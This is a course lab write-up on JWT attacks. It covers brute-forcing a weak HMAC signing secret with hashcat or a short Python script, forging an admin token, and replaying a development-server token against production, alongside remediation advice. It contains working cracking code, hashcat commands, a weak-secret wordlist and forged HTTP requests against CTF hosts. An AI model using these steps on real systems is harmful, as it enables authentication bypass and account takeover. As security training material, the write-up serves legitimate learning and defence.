# JSON Web Token (JWT) Attacks — Lab Writeups

**Author:** Yagnesh Poojary  
**Course:** Nahamsec Hands-On Web Exploitation  
**Profile:** [TryHackMe](https://tryhackme.com/p/Ryuk77) | [GitHub](https://github.com/VOYAGER-PROBE/web-security-writeups) | [LinkedIn](https://www.linkedin.com/in/yagnesh-poojary-7b7a161a8)

> Personal lab writeups documenting hands-on JWT attack techniques including secret key cracking and token forging for privilege escalation.

---

## Table of Contents

1. [What is a JWT?](#what-is-a-jwt)
2. [Key Concept — JWT Secret Keys](#key-concept--jwt-secret-keys)
3. [Lab — Cracking and Forging JWTs](#lab--cracking-and-forging-jwts)
4. [Appendix — Hashcat Reference](#appendix--hashcat-reference)
5. [Key Takeaways](#key-takeaways)

---

## What is a JWT?

A JSON Web Token (JWT) is a compact, URL-safe token used for authentication and authorization. It consists of three Base64-encoded parts separated by dots:

```
Header.Payload.Signature
```

**Example:**
```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9
.eyJ1c2VybmFtZSI6Imd1ZXN0IiwiYWNjZXNzIjoidXNlciJ9
.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c
```

| Part | Contains | Example Content |
|---|---|---|
| Header | Algorithm type, token type | `{"alg":"HS256","typ":"JWT"}` |
| Payload | Claims — user data, roles, permissions | `{"username":"guest","access":"user"}` |
| Signature | Cryptographic lock | HMAC-SHA256 of Header + Payload + Secret Key |

The Payload is only **Base64 encoded** — not encrypted. Anyone can decode it. The **Signature** is what prevents tampering, because it requires the secret key to regenerate.

---

## Key Concept — JWT Secret Keys

### How the Signature Works

The signature is calculated as:

```
HMAC-SHA256(Base64(Header) + "." + Base64(Payload), SecretKey)
```

If the server uses a **weak or common secret key** (such as `secret`, `secure`, `admin`, `password`), an attacker can:

1. Guess the key offline using a wordlist
2. Regenerate a valid signature for any payload they craft
3. Forge an admin token without ever knowing the real user's credentials

### Case Sensitivity Is Absolute

Cryptography is completely literal. To a computer:

```
"Secure"  ≠  "secure"  ≠  "SECURE"
```

A single capitalized letter produces an entirely different signature. When brute-forcing JWT secret keys, always test:

- All lowercase: `secure`
- All uppercase: `SECURE`
- Title case: `Secure`
- Common variations: `s3cure`, `secur3`

---

## Lab — Cracking and Forging JWTs

**Vulnerability Type:** Weak JWT Secret Key → Token Forgery → Privilege Escalation  
**Severity:** Critical  
**Impact:** Attacker forges admin JWT token without valid credentials

### Overview

The target application issues JWTs to authenticated users. The token contains a `username` field set to `guest` and an `access` field controlling privilege level. The application signs tokens with a weak, guessable secret key. Once cracked, the attacker can forge a token with `username: admin` and bypass all authorization checks.

---

### Step A — Extract and Clean the Token

Copy the JWT from your browser (typically found in):
- `localStorage` via browser DevTools Console: `localStorage.getItem('token')`
- Cookie storage in DevTools → Application → Cookies
- Authorization header in Burp Suite HTTP history: `Authorization: Bearer <token>`

**Critical:** Save the token as one single continuous line with:
- No extra spaces
- No line breaks
- No `Bearer ` prefix
- No quotation marks

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6Imd1ZXN0IiwiYWNjZXNzIjoidXNlciJ9.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c
```

---

### Step B — Crack the Secret Key

Two methods are available depending on the environment.

---

#### Method 1 — Hashcat (Preferred, Fastest)

Save the raw token to a file:

```bash
echo "YOUR_JWT_TOKEN_HERE" > jwt.txt
```

Run Hashcat with JWT mode and a dictionary attack:

```bash
hashcat -m 16500 -a 0 jwt.txt passwords.txt
```

If the key is found, Hashcat outputs:

```
YOUR_JWT_TOKEN_HERE:secure

Session..........: hashcat
Status...........: Cracked
```

See the [Appendix](#appendix--hashcat-reference) for full flag breakdown.

---

#### Method 2 — Python Script (Fallback for Restricted Environments)

If Hashcat is unavailable, use this Python script to brute-force the secret key from a wordlist.

Create a file named `crack.py`:

```python
import base64
import hmac
import hashlib

# 1. Paste the target token string here
token = "YOUR_JWT_TOKEN_HERE"
parts = token.split('.')

# 2. Extract the header and payload for cryptographic checking
header_payload = f"{parts[0]}.{parts[1]}".encode()
target_signature = parts[2]

# 3. Add your key guesses here (test lowercase, uppercase, and variations)
wordlist = ["password", "secret", "secure", "admin", "Secure", "SECRET"]

print("[*] Brute-forcing the secret key...")

for key in wordlist:
    key_bytes = key.encode()

    # Re-calculate the HMAC-SHA256 signature using the current guess
    calculated_hmac = hmac.new(
        key_bytes,
        header_payload,
        hashlib.sha256
    ).digest()

    guess_signature = base64.urlsafe_b64encode(
        calculated_hmac
    ).decode().replace('=', '')

    # Check if our calculated signature matches the token's real signature
    if guess_signature == target_signature:
        print(f"\n[+] KEY FOUND: {key}\n")
        exit()

print("[-] No key matched from this list.")
```

Run the script:

```bash
python3 crack.py
```

**How the script works:**

| Step | What Happens |
|---|---|
| Split the token | Separates Header, Payload, and Signature |
| Encode header + payload | Recreates the signing input |
| HMAC-SHA256 with guessed key | Calculates what the signature *should* be |
| Base64url encode | Converts to JWT-compatible format |
| Compare signatures | If they match — key found |

The script replicates exactly what the server does when issuing the token. If our calculated signature matches the token's real signature, our key guess is correct.

---

### Step C — Forge the Admin Token via JWT.io

Once the secret key is discovered (e.g., `secure`):

**1. Open [JWT.io](https://jwt.io) in your browser**

**2. Paste the original token** into the Encoded panel on the left side

**3. Modify the Payload** on the right side:

Original payload:
```json
{
  "username": "guest",
  "access": "user"
}
```

Modified payload:
```json
{
  "username": "admin",
  "access": "admin"
}
```

**4. Enter the discovered secret key:**
- Scroll to the **Verify Signature** section
- Delete the placeholder text `your-256-bit-secret`
- Type the cracked key: `secure`

**5. Copy the new token** from the left-hand Encoded panel — JWT.io automatically recalculates the signature using your key.

**6. Submit the forged token** to the target application:
- Replace the token in `localStorage`: `localStorage.setItem('token', 'NEW_TOKEN_HERE')`
- Or intercept a request in Burp Suite and replace the `Authorization: Bearer` value

**Result:** The server validates the signature (which is now correct using the known key), reads `username: admin` from the payload, and grants administrative access.

---

### Why This Works

The server's validation logic:

```python
# Server checks:
decoded = jwt.decode(token, secret_key, algorithms=["HS256"])
# If signature matches → trust the payload claims
if decoded['access'] == 'admin':
    grant_admin_access()
```

The server trusts the payload claims because the signature is valid. It has no way to know we forged the payload — as long as we sign it with the correct key, the token appears legitimate.

---

### Common Weak JWT Secret Keys to Test

```
secret
secure
Secure
SECRET
password
admin
key
jwt
token
test
dev
development
1234
12345
qwerty
changeme
supersecret
mysecret
jwtSecret
```

---

## Lab 2 — Production Server vs Development Server JWT Trust Misconfiguration

**Vulnerability Type:** Cross-Environment JWT Trust Misconfiguration  
**Severity:** High  
**Impact:** Authentication bypass — bypassing Production-specific registration restrictions using a Development-issued JWT

### Lab Overview

This lab consists of two separate server environments:

| Environment | Behavior |
|---|---|
| Development Server | Allows free user registration, login, and JWT issuance |
| Production Server | Restricts registration to `@privateco.ctf` email domain only |

### Initial Observation

Attempting a normal registration on the Production Server fails:

```http
POST / HTTP/1.1
Host: production.ctfhub.io

email=as@as.com&password=test
```

Response:
```
Registrations only allowed from @privateco.ctf
```

Production is intended to prevent arbitrary public registrations — only internal company email addresses are permitted.

---

### Testing JWT Reuse Between Environments

**Step 1 — Register and authenticate on Development Server**

Created an account freely on the Development Server (no domain restriction). After login, a JWT was issued:

```
Cookie: token=eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyX2lkIjo1fQ.02sSqhnYgMKCUlETC8VyLyrNOiY-oSYn4kmFvE0aylA
```

**Step 2 — Replay the Development JWT against the Production Server**

Manually added the Development-issued JWT cookie to a registration request sent to Production:

```http
POST / HTTP/1.1
Host: gj3ng00er5z6.ctfhub.io
Cookie: token=eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyX2lkIjo1fQ.02sSqhnYgMKCUlETC8VyLyrNOiY-oSYn4kmFvE0aylA
Content-Type: application/x-www-form-urlencoded

email=as%40as.com&password=test
```

**Result:** Account successfully created on Production despite using a non-`@privateco.ctf` email address.

---

### Security Observations

The successful bypass reveals several underlying issues:

- The Production Server accepted a JWT generated by the Development Server
- Both environments share the same JWT signing key and configuration
- Production validates only the JWT signature — not which environment issued the token
- Authentication trust boundaries between Development and Production are not separated

---

### Why This Is Dangerous

Development environments are inherently less secure:
- More users have access (developers, testers, contractors)
- Debugging features are often enabled
- Security controls are weaker
- Test accounts can be created freely without restrictions

If Production trusts Development-issued tokens, the attack chain becomes:

```
1. Attacker registers freely on Development Server
        ↓
2. Development Server issues a valid signed JWT
        ↓
3. Attacker replays JWT against Production Server
        ↓
4. Production validates the signature (correct — same key used)
        ↓
5. Production trusts the token and bypasses domain restriction
        ↓
6. Attacker gains access to Production environment
```

Development effectively becomes a stepping stone into Production.

---

### Root Cause

The Production Server performs:

```
✔  JWT signature validation (is the token cryptographically valid?)
✘  Environment validation (was this token issued by Production?)
✘  Issuer claim verification (does the `iss` claim match Production?)
```

A properly designed system would use:

```json
{
  "user_id": 5,
  "iss": "https://production.privateco.ctf",
  "env": "production"
}
```

And validate:
```python
if decoded['iss'] != 'https://production.privateco.ctf':
    return 401 Unauthorized
```

---

### Proper Remediation

| Fix | Description |
|---|---|
| Separate signing keys | Development and Production must use entirely different JWT secret keys |
| Issuer (`iss`) claim validation | Production must reject tokens whose `iss` claim doesn't match its own identifier |
| Separate authentication systems | Dev and Prod should have isolated identity providers |
| Environment-specific token validation | Tokens must be explicitly bound to the environment that issued them |

---

### Testing Checklist — Cross-Environment JWT Trust

When testing applications with multiple environments, always check:

- Do Development and Production use the same JWT secret key?
- Are tokens issued by one environment accepted by another?
- Is the `iss` (issuer) claim present and validated server-side?
- Is the `aud` (audience) claim present and enforced?
- Are there staging/QA environments that share Production's signing configuration?

Cross-environment JWT trust can lead to authentication bypasses, privilege escalation, and full Production environment compromise.

---

## Appendix — Hashcat Reference

Full command structure for JWT cracking:

```bash
hashcat -m 16500 -a 0 jwt.txt passwords.txt
```

| Flag | Value | Meaning |
|---|---|---|
| `-m` | `16500` | **Mode** — specifies the hashing algorithm. `16500` tells Hashcat the target is a JWT (HMAC-SHA256 signature) |
| `-a` | `0` | **Attack Mode** — `0` = Straight/Dictionary Attack. Hashcat reads words sequentially from the wordlist without modification |
| `jwt.txt` | — | Target file containing the raw, unedited JWT token string (one token per line) |
| `passwords.txt` | — | Wordlist file containing candidate secret keys to test |

**Optional useful flags:**

```bash
hashcat -m 16500 -a 0 jwt.txt passwords.txt --show
# --show: Displays previously cracked results from the potfile

hashcat -m 16500 -a 0 jwt.txt passwords.txt -r rules/best64.rule
# -r: Apply mutation rules to wordlist (appends numbers, capitalizes, etc.)

hashcat -m 16500 -a 3 jwt.txt ?a?a?a?a?a?a
# -a 3: Brute-force mode — tries all character combinations up to 6 chars
```

**Recommended wordlists for JWT cracking:**
- `rockyou.txt` — most commonly used, covers weak passwords
- `SecLists/Passwords/Common-Credentials/` — curated weak credential lists
- Custom wordlists built from target application context (company name, product name, etc.)

---

## Key Takeaways

**JWTs are not encrypted — they are signed.** The payload is Base64-encoded and readable by anyone. The only security guarantee comes from the signature, which requires the secret key.

**A weak secret key completely defeats JWT security.** If the key can be guessed from a wordlist, the entire authentication mechanism is compromised — any token can be forged for any user or role.

**Case sensitivity matters in cryptography.** `secure` and `Secure` produce entirely different signatures. Always test multiple case variations when brute-forcing.

**JWT.io is your forging tool.** Once the key is known, JWT.io recalculates a valid signature for any payload you craft — making privilege escalation trivial.

**The Python fallback method is portable.** In CTF environments or restricted terminals where Hashcat is unavailable, the Python script achieves identical results using only the standard library.

**Testing checklist for JWT vulnerabilities:**
- Decode the payload and inspect all claims (role, access, username, admin flags)
- Test `alg: none` attack — remove the signature entirely
- Test algorithm confusion (RS256 → HS256)
- Attempt secret key brute-force with common wordlists
- Check if tokens expire (`exp` claim) or can be reused indefinitely

---

*Writeups based on hands-on lab completion from Nahamsec's Hands-On Web Exploitation course*
